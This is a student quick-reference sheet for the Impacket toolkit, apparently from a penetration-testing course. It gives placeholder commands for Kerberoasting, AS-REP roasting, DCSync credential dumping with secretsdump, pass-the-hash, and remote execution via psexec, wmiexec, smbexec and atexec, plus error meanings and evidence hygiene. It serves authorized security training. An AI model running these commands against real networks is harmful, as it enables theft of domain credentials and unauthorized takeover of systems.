---
id: CHEAT-08
title: Impacket
type: shared-quick-reference
status: validated
version: "1.0.0"
owner: TCOD
audience: [student]
export: include
last_reviewed: 2026-08-19
tags: []
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-08-19
---

# Impacket

> [!note]
> Kali package names may expose commands with an `impacket-` prefix. Python/pip installations may expose script names without it. Use `command -v`, package documentation, and `--help` to confirm.

## Common Authentication Forms

Password:

```text
DOMAIN/user:password@target
```

Prompt for password:

```text
DOMAIN/user@target
```

NTLM hash:

```text
-hashes LMHASH:NTHASH
```

Often the blank LM hash can be represented as:

```text
-hashes :NTHASH
```

Kerberos cache:

```bash
export KRB5CCNAME=/path/to/ticket.ccache
```

Then use `-k -no-pass` where supported.

## `GetUserSPNs`

List SPNs:

```bash
impacket-GetUserSPNs \
  <DOMAIN_FQDN>/<USER>:'<PASSWORD>' \
  -dc-ip <DC_IP>
```

Request TGS tickets:

```bash
impacket-GetUserSPNs \
  <DOMAIN_FQDN>/<USER>:'<PASSWORD>' \
  -dc-ip <DC_IP> \
  -request \
  -outputfile kerberoast.hashes
```

## `GetNPUsers`

Identify/request AS-REP roastable users where preauthentication is disabled:

```bash
impacket-GetNPUsers \
  <DOMAIN_FQDN>/ \
  -dc-ip <DC_IP> \
  -usersfile users.txt \
  -format hashcat \
  -outputfile asrep.hashes
```

Authenticated domain query:

```bash
impacket-GetNPUsers \
  <DOMAIN_FQDN>/<USER>:'<PASSWORD>' \
  -dc-ip <DC_IP> \
  -request
```

## `secretsdump`

Targeted DCSync proof:

```bash
impacket-secretsdump \
  '<DOMAIN>/<USER>:<PASSWORD>@<DC_IP>' \
  -just-dc-user <TARGET_ACCOUNT>
```

Domain replication dump where explicitly authorized:

```bash
impacket-secretsdump \
  '<DOMAIN>/<USER>:<PASSWORD>@<DC_IP>' \
  -just-dc \
  -outputfile domain-replication
```

Local/remote SAM and LSA extraction requires appropriate administrative access and may be blocked by modern protections. Distinguish local secrets from domain replication material.

## `psexec`, `wmiexec`, `smbexec`

Administrative remote execution:

```bash
impacket-psexec \
  '<DOMAIN>/<USER>:<PASSWORD>@<TARGET>'
```

```bash
impacket-wmiexec \
  '<DOMAIN>/<USER>:<PASSWORD>@<TARGET>'
```

```bash
impacket-smbexec \
  '<DOMAIN>/<USER>:<PASSWORD>@<TARGET>'
```

Hash example:

```bash
impacket-wmiexec \
  -hashes :<NTLM_HASH> \
  '<DOMAIN>/<USER>@<TARGET>'
```

These mechanisms differ in artifacts, service creation, output behavior, and endpoint-control visibility.

## `atexec`

Scheduled-task-based command execution:

```bash
impacket-atexec \
  '<DOMAIN>/<USER>:<PASSWORD>@<TARGET>' \
  '<COMMAND>'
```

## `smbserver`

Authenticated SMB2 transfer server:

```bash
sudo impacket-smbserver \
  <SHARE_NAME> \
  <LOCAL_DIRECTORY> \
  -smb2support \
  -user '<USER>' \
  -password '<PASSWORD>'
```

## `rpcdump`

```bash
impacket-rpcdump '<DOMAIN>/<USER>:<PASSWORD>@<TARGET>'
```

## `lookupsid`

```bash
impacket-lookupsid \
  '<DOMAIN>/<USER>:<PASSWORD>@<TARGET>'
```

## `GetADUsers`

```bash
impacket-GetADUsers \
  -all \
  -dc-ip <DC_IP> \
  '<DOMAIN_FQDN>/<USER>:<PASSWORD>'
```

## Ticket Utilities

Inspect a credential cache:

```bash
klist
```

Create/use tickets only in labs where the exercise explicitly authorizes it. Track domain SID, account RID, SPN, clock skew, DNS, and `KRB5CCNAME`.

## Common Errors

```text
KDC_ERR_C_PRINCIPAL_UNKNOWN → account/domain naming mismatch
KDC_ERR_S_PRINCIPAL_UNKNOWN → SPN/hostname mismatch
Clock skew → synchronize time
Connection refused → service/listener absent
STATUS_LOGON_FAILURE → credential/context error
Replication access denied → identity lacks DCSync rights
SMB works but remote exec fails → not local administrator or endpoint control blocks method
```

## Evidence Hygiene

- Use targeted extraction before broad collection.
- Never commit NTLM hashes, Kerberos tickets, or secretsdump output.
- Record exact command and scope.
- Remove generated services/tasks where applicable.
- Delete credential material during reset.
